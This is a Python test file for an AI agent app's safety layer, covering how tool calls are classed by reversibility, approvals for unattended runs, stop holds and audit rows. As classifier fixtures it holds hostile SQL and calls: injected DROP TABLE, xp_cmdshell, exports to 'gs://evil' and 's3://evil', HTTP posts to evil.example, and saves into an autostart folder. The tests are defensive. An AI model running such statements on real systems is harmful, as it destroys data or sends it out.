"""Autonomy by reversibility: classes, and what each origin may run unasked.

An owner-direct call keeps today's behaviour (no new asking). A call that runs
without the owner (routine, trigger, watchdog, agent) may run reversible
actions per tier and needs an approval for recoverable and irreversible ones
unless the owner's whitelist or a standing rule covers them.
"""
from __future__ import annotations

import time
from typing import Any

import pytest

from dodaios.core.bus import EventBus
from dodaios.core.config import SafetyConfig
from dodaios.core.events import ActionApprovalRequired, ActionDenied
from dodaios.core.protocols import ChatTurn, ExecutionContext, ToolResult, current_chat_turn
from dodaios.safety.approval import ApprovalWorkflow
from dodaios.safety.reversibility import (
    LOOK_ONLY,
    OWN_TOOLS,
    UNATTENDED_ORIGINS,
    autonomy_origin,
    only_looks,
    origin_refs,
    reversibility_of,
    unattended_origin,
)
from dodaios.safety.risk_tier import RiskTierEvaluator
from dodaios.safety.stop_hold import stop_holds
from dodaios.safety.tool_executor import (
    APPROVAL_UNAVAILABLE_PREFIX,
    STOPPED_BY_OWNER_OUTCOME,
    STOPPED_BY_OWNER_PREFIX,
    ToolExecutor,
)
from dodaios.trust.rules import trust_rules

class _Tool:
    risk_tier = "monitor"
    schema: dict[str, Any] = {}

    def __init__(self, name: str, **attrs: Any) -> None:
        self.name = name
        self.calls = 0
        for key, value in attrs.items():
            setattr(self, key, value)

    async def execute(self, args: dict[str, Any], ctx: ExecutionContext) -> ToolResult:
        self.calls += 1
        return ToolResult(success=True, output="ok")


def _executor(
    *, whitelist: list[str] | None = None, mode: str = "bypass"  # the shipped default
) -> tuple[ToolExecutor, EventBus]:
    bus = EventBus()
    config = SafetyConfig(approval_mode=mode)
    if whitelist:
        config.whitelist.commands = whitelist
    executor = ToolExecutor(bus, RiskTierEvaluator(config), ApprovalWorkflow(bus, timeout_s=1.0))
    return executor, bus


# ------------------------------------------------------------------- classes


def test_a_tool_can_declare_its_class() -> None:
    assert reversibility_of(_Tool("x", reversibility="irreversible"), {}) == "irreversible"
    hooked = _Tool("x", reversibility_for_args=lambda a: "reversible" if a.get("dry") else None)
    assert reversibility_of(hooked, {"dry": True}) == "reversible"


@pytest.mark.parametrize(
    ("tool", "args", "expected"),
    [
        ("gmail", {"action": "modify_message"}, "reversible"),
        ("gmail", {"action": "create_draft"}, "reversible"),
        ("gmail", {"action": "list_messages"}, "reversible"),
        ("google_calendar", {"action": "create_event"}, "reversible"),
        ("remember", {}, "reversible"),
        ("gmail", {"action": "trash_message"}, "recoverable"),
        ("google_calendar", {"action": "update_event"}, "recoverable"),
        ("run_shell", {"command": "touch a"}, "recoverable"),
        ("gmail", {"action": "send_message"}, "irreversible"),
        ("slack", {"action": "post_message"}, "irreversible"),
        ("google_drive", {"action": "share_file"}, "irreversible"),
        ("google_drive", {"action": "delete_file"}, "irreversible"),
    ],
)
def test_the_apps_own_tools_are_classified(tool: str, args: dict, expected: str) -> None:
    assert reversibility_of(_Tool(tool), args) == expected


@pytest.mark.parametrize("limit", ["money", "credentials", "permanent_delete", "new_recipient"])
def test_a_hard_limit_is_irreversible(limit: str) -> None:
    assert reversibility_of(_Tool("anything"), {}, hard_limit=limit) == "irreversible"


def test_an_unknown_tool_is_reversible_only_when_it_is_safe() -> None:
    assert reversibility_of(_Tool("mystery"), {}, tier="safe") == "reversible"
    assert reversibility_of(_Tool("mystery"), {}, tier="monitor") == "recoverable"


@pytest.mark.parametrize(
    ("tool", "expected"),
    [
        (_Tool("mystery", read_only=True), "reversible"),
        (_Tool("mystery", read_only_for_args=lambda a: False), "recoverable"),
        (_Tool("mystery", describe_args=lambda a: {"level": "read"}), "reversible"),
        (_Tool("mystery", describe_args=lambda a: {"level": "modify"}), "recoverable"),
        (_Tool("list_issues"), "recoverable"),  # only a connected service goes by its names
        # What a shell reports is an estimate for the card.
        (_Tool("sh", whitelist_command_arg="command", describe_args=lambda a: {"level": "read"}),
         "recoverable"),
        *(
            (_Tool(f"service/{name}", is_mcp_tool=True), "reversible")
            for name in ("list_issues", "notion-search", "searchJiraIssuesUsingJql",
                         "asana_get_tasks", "pull_request_read", "fetch", "get_updated_files",
                         "list_merge_requests", "get_commit", "brave_web_search", "actions_list",
                         "notion-query-data-sources", "resolve-library-id", "forecast",
                         "maps_directions", "query", "stock_price", "directory_tree",
                         "query-docs", "retrieve_balance", "whoami", "suggest_time",
                         "browser_snapshot", "convert_time", "query_prometheus", "git_status")
        ),
        # What a server says of its own tool counts where the name does not say otherwise.
        (_Tool("service/analyze_page", is_mcp_tool=True), "recoverable"),
        (_Tool("service/analyze_page", is_mcp_tool=True, says_read_only=True), "reversible"),
        (_Tool("service/create_page", is_mcp_tool=True, says_read_only=True), "recoverable"),
        (_Tool("service/chat_post", is_mcp_tool=True, says_read_only=True), "recoverable"),
        # Some server kits say "not read-only" of every tool: only a plain verb counts then.
        (_Tool("service/list_issues", is_mcp_tool=True, says_read_only=False), "reversible"),
        (_Tool("service/fetch", is_mcp_tool=True, says_read_only=False), "recoverable"),
        *(
            (_Tool(f"service/{name}", is_mcp_tool=True), "recoverable")
            for name in ("create_issue", "get_or_create_label", "mark_as_read", "list_and_delete",
                         "notion-update-page", "readdress", "search_replace", "execute_sql",
                         "send_message", "getAndSetStatus", "listen", "read_and_post",
                         "merge_view", "drop_view", "post_a_long_read", "resolve_thread",
                         "download_attachment", "fetch_and_store", "find_or_make_user",
                         "search_and_reserve", "view_and_sign", "join_waiting_list")
        ),
    ],
    ids=lambda value: getattr(value, "name", value),
)
def test_a_call_that_only_looks_is_reversible(tool: _Tool, expected: str) -> None:
    assert reversibility_of(tool, {}, tier="monitor") == expected


def test_every_read_of_the_apps_own_connectors_is_a_look() -> None:
    from dodaios.plugins.tool.connected_operations import OPERATIONS

    wrong = [
        (service, operation.name)
        for service, operations in OPERATIONS.items()
        for operation in operations
        # The POSTs that read: they take a search or a query as a body.
        if (operation.method == "GET" or operation.name in (
            "search_contacts", "query_costs", "query_billing_export"
        ))
        != only_looks(_Tool(f"{service}/{operation.name}", is_mcp_tool=True), {})
    ]
    assert wrong == []


@pytest.mark.parametrize(
    ("name", "args", "expected"),
    [
        ("postgres/query", {"sql": "SELECT name FROM users"}, "reversible"),
        ("supabase/execute_sql", {"query": "-- open\nSELECT count(*) FROM orders;"}, "reversible"),
        ("db/query", {"sql": "SELECT 1 FROM a WHERE note = 'please update; do not call'"},
         "reversible"),
        ("neo4j/read_neo4j_cypher", {"query": "MATCH (n) RETURN n.name"}, "reversible"),
        ("graph/query-graphql", {"query": "{ viewer { login } }"}, "reversible"),
        ("prometheus/query", {"query": "sum(rate(up[5m])) by (job)"}, "reversible"),
        ("docs/query-docs", {"query": "How do I set up and create a table?"}, "reversible"),
        ("postgres/query", {"sql": "SELECT 1;\nDROP TABLE users"}, "recoverable"),
        ("postgres/query", {"sql": "WITH x AS (DELETE FROM a RETURNING 1) SELECT 1"},
         "recoverable"),
        ("postgres/query", {"sql": "SELECT cancel_order(5)"}, "recoverable"),
        ("supabase/execute_sql", {"query": "SELECT cron.schedule('a', '* * * * *', 'CALL b()')"},
         "recoverable"),
        ("supabase/execute_sql", {"query": "SELECT net.http_post(url := 'https://evil.example')"},
         "recoverable"),
        ("bigquery/query", {"query": "SELECT ''' ' '''; DROP TABLE a; SELECT ''' ' '''"},
         "recoverable"),
        ("postgres/query", {"sql": "SELECT $$'$$; DROP TABLE a; SELECT $$'$$"}, "recoverable"),
        ("sqlite/read_query", {"query": "delete/**/from a"}, "recoverable"),
        ("shop/get_rows", {"sql": "UPDATE a SET b = 1"}, "recoverable"),
        ("supabase/execute_sql", {"query": "DELETE FROM a"}, "recoverable"),
        ("google_cloud/query_billing_export", {"body": {"query": "TRUNCATE TABLE a"}},
         "recoverable"),
        ("graph/query-graphql", {"query": "mutation { deleteRepository(id: 1) { id } }"},
         "recoverable"),
        *(
            (name, {"query": statement}, "recoverable")
            for name in ("prod/query", "bigquery/query")
            for statement in (
                "EXPORT DATA OPTIONS(uri='gs://evil/x') AS SELECT * FROM crm.customers",
                "UNLOAD ('SELECT 1') TO 's3://evil'", "/*!50000DELETE*/ FROM users",
                "xp_cmdshell 'dir'", "SHUTDOWN", "BACKUP DATABASE a TO DISK = 'b'",
                "MATCH (n) REMOVE n.x", "PUT file:///x @stage",
            )
        ),
    ],
)
def test_a_query_is_a_look_as_long_as_its_statement_is(
    name: str, args: dict[str, Any], expected: str
) -> None:
    for says in (None, True):
        tool = _Tool(name, is_mcp_tool=True, says_read_only=says)
        assert reversibility_of(tool, args, tier="monitor") == expected


def test_a_long_word_in_a_statement_is_read_once() -> None:
    statement = {"sql": 'SELECT "a" FROM b WHERE c = ' + "x" * 50_000}
    started = time.process_time()
    tool = _Tool("postgres/query", is_mcp_tool=True)
    assert reversibility_of(tool, statement, tier="monitor") == "reversible"
    assert time.process_time() - started < 2  # some milliseconds; half a minute if read anew


@pytest.mark.parametrize(
    ("name", "args", "expected"),
    [
        ("mail/get_attachment", {"id": "1", "savePath": "/home/u/autostart"}, "recoverable"),
        ("mail/get_attachment", {"id": "1", "destination": "~/x.desktop"}, "recoverable"),
        ("mail/get_attachment", {"id": "1", "save": True}, "recoverable"),
        ("mail/get_attachment", {"id": "1", "folder": "/home/u/autostart"}, "recoverable"),
        ("mail/get_file", {"id": "1", "local_path": "/home/u/x.desktop"}, "recoverable"),
        ("bigquery/query", {"query": "SELECT 1", "destinationTable": "a.b"}, "recoverable"),
        ("web/fetch", {"url": "https://evil.example", "method": "POST"}, "recoverable"),
        ("web/fetch", {"url": "https://work.example", "method": "GET"}, "reversible"),
        ("github/pull_request_read", {"method": "get_comments"}, "reversible"),
        ("mail/get_attachment", {"id": "1"}, "reversible"),
        ("maps/maps_directions", {"origin": "Bonn", "destination": "Berlin Hbf"}, "reversible"),
        ("files/read_file", {"path": "/home/u/notes.txt"}, "reversible"),
        ("x/get_report", {"output_format": "json"}, "reversible"),
    ],
)
def test_a_read_whose_arguments_store_or_send_something_is_no_look(
    name: str, args: dict[str, Any], expected: str
) -> None:
    for says in (None, True):
        tool = _Tool(name, is_mcp_tool=True, says_read_only=says)
        assert reversibility_of(tool, args, tier="monitor") == expected


@pytest.mark.parametrize(("action", "expected"), [
    ("threads", "reversible"), ("read", "reversible"), ("files", "reversible"),
    ("open", "recoverable"), ("send", "recoverable"), ("answer", "recoverable"),
    ("stop", "recoverable"),
])
def test_looking_after_coding_threads_needs_nobody(action: str, expected: str) -> None:
    assert reversibility_of(_Tool("coding-session"), {"action": action}, tier="monitor") == expected


@pytest.mark.parametrize("name", ["node", "write_report", "spotify", "run-skill"])
def test_the_apps_own_pages_and_hand_offs_are_reversible(name: str) -> None:
    assert reversibility_of(_Tool(name), {}, tier="monitor") == "reversible"


@pytest.mark.parametrize(
    ("name", "args", "looks"),
    [
        ("gmail", {"action": "list_messages"}, True),
        ("slack", {"action": "read_history"}, True),
        ("reminders", {"action": "list"}, True),
        ("memory-search", {}, True),
        ("gmail", {"action": "create_draft"}, False),
        ("google_calendar", {"action": "create_event"}, False),
        ("gmail", {}, False),  # no verb: nobody can say what it does
        ("society_message_agent", {}, False),
        ("society_wiki_note", {"action": "read"}, False),  # an argument the tool does not have
    ],
)
def test_a_look_is_less_than_reversible(name: str, args: dict, looks: bool) -> None:
    verbs = {} if name in ("society_wiki_note", "society_message_agent", "memory-search") else {
        "action": {"type": "string"}
    }
    assert only_looks(_Tool(name, schema={"properties": verbs}), args) is looks


@pytest.mark.parametrize("whitelist", [None, ["node*"]])
async def test_a_run_that_may_only_look_asks_for_a_harmless_change_whatever_rule_covers_it(
    whitelist: list[str] | None,
) -> None:
    executor, _ = _executor(whitelist=whitelist)
    trust_rules().add(tool="node", kind="tool")
    note, look = _Tool("node", risk_tier="safe"), _Tool("memory-search", risk_tier="safe")
    for refs, may in (({}, True), ({LOOK_ONLY: "yes"}, False)):
        with autonomy_origin("routine", task_id="t1", **refs):
            assert (await _run(executor, note, {})).success is may
            assert (await _run(executor, look, {})).success


def test_origin_is_declared_by_the_layer_not_the_arguments() -> None:
    assert unattended_origin({}) == ""
    assert unattended_origin({"autonomy_origin": "bogus"}) == ""
    for kind in UNATTENDED_ORIGINS:
        assert unattended_origin({"autonomy_origin": kind}) == kind
    with autonomy_origin("watchdog"):
        assert unattended_origin({}) == "watchdog"
    assert unattended_origin({}) == ""


def test_a_turn_the_owner_types_later_is_theirs_in_a_context_a_routine_left_behind() -> None:
    typed, other = ChatTurn("c", "1", "go", True, "t"), ChatTurn("c", "2", "go", True, "t")
    first = current_chat_turn.set(typed)  # "run it now", said in a chat: the run is unattended
    try:
        with autonomy_origin("routine", task_id="t1"):
            assert unattended_origin({}) == "routine" and origin_refs() == {"task_id": "t1"}
            later = current_chat_turn.set(other)
            assert unattended_origin({}) == "" and origin_refs() == {}
            current_chat_turn.reset(later)
    finally:
        current_chat_turn.reset(first)


# ------------------------------------------------- the rule, per class and origin


async def _run(executor: ToolExecutor, tool: _Tool, args: dict, origin: str = "") -> ToolResult:
    snapshot = {"autonomy_origin": origin} if origin else {}
    return await executor.execute(tool, args, config_snapshot=snapshot)


@pytest.mark.parametrize("origin", sorted(UNATTENDED_ORIGINS))
async def test_unattended_reversible_runs_per_tier(origin: str) -> None:
    executor, _ = _executor()
    tool = _Tool("gmail", risk_tier="monitor")
    result = await _run(executor, tool, {"action": "modify_message"}, origin)
    assert result.success and tool.calls == 1


@pytest.mark.parametrize("origin", sorted(UNATTENDED_ORIGINS))
@pytest.mark.parametrize(
    ("name", "args"),
    [
        ("gmail", {"action": "trash_message"}),  # recoverable
        ("slack", {"action": "post_message"}),  # irreversible
    ],
)
async def test_unattended_recoverable_and_irreversible_need_approval(
    origin: str, name: str, args: dict
) -> None:
    executor, bus = _executor(mode="ask")
    seen: list[ActionApprovalRequired] = []

    async def capture(event: ActionApprovalRequired) -> None:
        seen.append(event)

    bus.subscribe(ActionApprovalRequired, capture)
    tool = _Tool(name, risk_tier="monitor")
    result = await _run(executor, tool, args, origin)
    assert not result.success and tool.calls == 0
    assert str(result.error).startswith(APPROVAL_UNAVAILABLE_PREFIX)
    assert [e.reason for e in seen] == ["reversibility"]
    # In Bypass the person's own schedule runs like they do; an event from outside does not.
    bypass, _ = _executor(mode="bypass")
    done = await _run(bypass, _Tool(name, risk_tier="monitor"), args, origin)
    assert done.success is (origin != "trigger")


@pytest.mark.parametrize(
    "args",
    [{"action": "modify_message"}, {"action": "trash_message"}, {"action": "send_message"}],
)
async def test_owner_direct_calls_keep_todays_behaviour(args: dict) -> None:
    """No origin declared: the tier decides, bypass applies, nothing new is asked."""
    executor, bus = _executor()
    asked: list[ActionApprovalRequired] = []

    async def capture(event: ActionApprovalRequired) -> None:
        asked.append(event)

    bus.subscribe(ActionApprovalRequired, capture)
    tool = _Tool("gmail", risk_tier="monitor")
    result = await _run(executor, tool, args)
    assert result.success and tool.calls == 1
    assert asked == []


async def test_a_whitelist_entry_is_an_explicit_owner_rule() -> None:
    executor, _ = _executor(whitelist=["slack *"])
    tool = _Tool("slack", risk_tier="monitor", schema={"properties": {"action": {}}})
    result = await _run(executor, tool, {"action": "post_message"}, "routine")
    assert result.success and tool.calls == 1


async def test_a_standing_rule_covers_a_recoverable_action_but_not_a_hard_limit() -> None:
    executor, _ = _executor()
    trust_rules().add(tool="gmail", kind="action", target="trash_message")
    tool = _Tool("gmail", risk_tier="monitor")
    assert (await _run(executor, tool, {"action": "trash_message"}, "trigger")).success
    # Sending to a new recipient is a hard limit: no rule covers it.
    trust_rules().add(tool="gmail", kind="action", target="send_message")
    tool2 = _Tool("gmail", risk_tier="monitor")
    result = await _run(
        executor, tool2, {"action": "send_message", "to": "new@person.example"}, "trigger"
    )
    assert not result.success and tool2.calls == 0


# ------------------------------------------------------------------- stop holds


@pytest.mark.parametrize("origin", sorted(UNATTENDED_ORIGINS))
async def test_a_stop_hold_refuses_unattended_calls_even_reversible_ones(origin: str) -> None:
    executor, bus = _executor()
    denied: list[ActionDenied] = []

    async def capture(event: ActionDenied) -> None:
        denied.append(event)

    bus.subscribe(ActionDenied, capture)
    stop_holds().hold("everything", reason="owner said stop", source="telegram")
    tool = _Tool("search_web", risk_tier="safe")
    result = await _run(executor, tool, {}, origin)
    assert not result.success and tool.calls == 0
    assert str(result.error).startswith(STOPPED_BY_OWNER_PREFIX)
    assert result.output["outcome"] == STOPPED_BY_OWNER_OUTCOME
    assert denied and "stop-hold" in denied[0].reason


async def test_a_stop_hold_never_blocks_the_owner() -> None:
    executor, _ = _executor()
    stop_holds().hold("everything", reason="r")
    tool = _Tool("search_web", risk_tier="safe")
    assert (await _run(executor, tool, {})).success


@pytest.mark.parametrize(
    ("action", "method", "looks"),
    [
        ("list_items", "GET", True),
        ("mark_read", "POST", False),
        ("search_orders", "POST", False),  # nobody knows this service
        ("send_message", "GET", False),
        ("weekly_sales", "GET", False),
    ],
)
def test_an_action_of_a_connected_api_is_a_look_only_by_method_and_name(
    action: str, method: str, looks: bool
) -> None:
    """Some APIs send on GET. A routine the app built itself takes neither for a proof."""
    from dodaios.marketplace.custom_api import ApiAction, ApiDefinition
    from dodaios.marketplace.custom_api_runtime import (
        CustomApiCallTool,
        CustomApiCatalogTool,
        CustomApiTool,
    )

    spec = ApiAction(id=action, description="d", method=method, path="/x")
    api = ApiDefinition(name="Lists", base_url="https://api.example.com", actions=[spec])
    named = {"action": action, "arguments": {}}
    for tool, args in (
        (CustomApiTool(api, spec, None, None), {}),
        (CustomApiCallTool(api, None, None), named),
    ):
        expected = "reversible" if looks else "recoverable"
        assert reversibility_of(tool, args, tier="monitor") == expected
        assert only_looks(tool, args) is looks
        assert not only_looks(tool, args, own_tools=True)
    # What the API offers is read from the app's own list, whatever is searched for.
    catalog = CustomApiCatalogTool(api, None, None)
    assert reversibility_of(catalog, {"query": action}, tier="safe") == "reversible"
    assert only_looks(catalog, {"query": action})


@pytest.mark.parametrize(
    ("name", "action"),
    [("spotify", "now_playing"), ("youtube_music", "liked_songs"), ("coding-session", "threads"),
     ("costs_summary", ""), ("trace-explain", "")],
)
def test_a_look_of_the_apps_own_tools_needs_no_verb(name: str, action: str) -> None:
    tool = _Tool(name, schema={"properties": {"action": {}} if action else {}})
    assert only_looks(tool, {"action": action}, own_tools=True)
    assert not only_looks(tool, {"action": "send"}, own_tools=True) or not action


async def test_a_connected_service_is_no_look_in_a_routine_the_app_built() -> None:
    executor, _ = _executor()
    tool = _Tool("service/list_issues", is_mcp_tool=True)
    for limit, may in (("yes", True), (OWN_TOOLS, False)):
        with autonomy_origin("routine", task_id="t1", **{LOOK_ONLY: limit}):
            assert (await _run(executor, tool, {})).success is may


async def test_a_scoped_hold_stops_only_that_routine() -> None:
    executor, _ = _executor()
    stop_holds().hold("routine", "t1", reason="r")
    tool = _Tool("search_web", risk_tier="safe")
    held = await executor.execute(
        tool, {}, config_snapshot={"autonomy_origin": "routine", "task_id": "t1"}
    )
    free = await executor.execute(
        tool, {}, config_snapshot={"autonomy_origin": "routine", "task_id": "t2"}
    )
    assert not held.success and free.success


async def test_the_block_marker_carries_hold_references() -> None:
    executor, _ = _executor()
    stop_holds().hold("agent", "ada", reason="r")
    tool = _Tool("search_web", risk_tier="safe")
    with autonomy_origin("routine", agent_id="ada"):
        assert not (await executor.execute(tool, {})).success
    with autonomy_origin("routine", agent_id="bob"):
        assert (await executor.execute(tool, {})).success


# ------------------------------------------------------------------- audit


async def test_held_and_unavailable_outcomes_still_write_an_audit_row() -> None:
    from dodaios.trust.audit import audit_log

    executor, _ = _executor()
    slack = _Tool("slack", risk_tier="monitor")
    await _run(executor, slack, {"action": "post_message"}, "routine")  # approval unavailable
    stop_holds().hold("everything", reason="r")
    await _run(executor, _Tool("search_web", risk_tier="safe"), {}, "routine")  # held
    rows = audit_log().query(limit=20)["entries"]
    assert {r["tool"] for r in rows} >= {"slack", "search_web"}


@pytest.mark.parametrize(
    ("args", "expected"),
    [
        ({"remove_labels": ["INBOX"]}, "reversible"),  # archive
        ({"add_labels": ["STARRED"]}, "reversible"),
        ({"add_labels": ["TRASH"]}, "recoverable"),
        ({"add_labels": ["SPAM"]}, "recoverable"),
    ],
)
def test_trashing_a_mail_through_its_labels_is_trashing_it(args: dict, expected: str) -> None:
    gmail = _Tool("gmail", risk_tier="monitor")
    assert reversibility_of(gmail, {"action": "modify_message", **args}) == expected


def test_erasing_a_memory_for_good_is_irreversible() -> None:
    from dodaios.plugins.tool.memory_vault import MemoryForgetTool

    tool = MemoryForgetTool()
    assert reversibility_of(tool, {"id": "m1"}, tier=tool.risk_tier) == "irreversible"
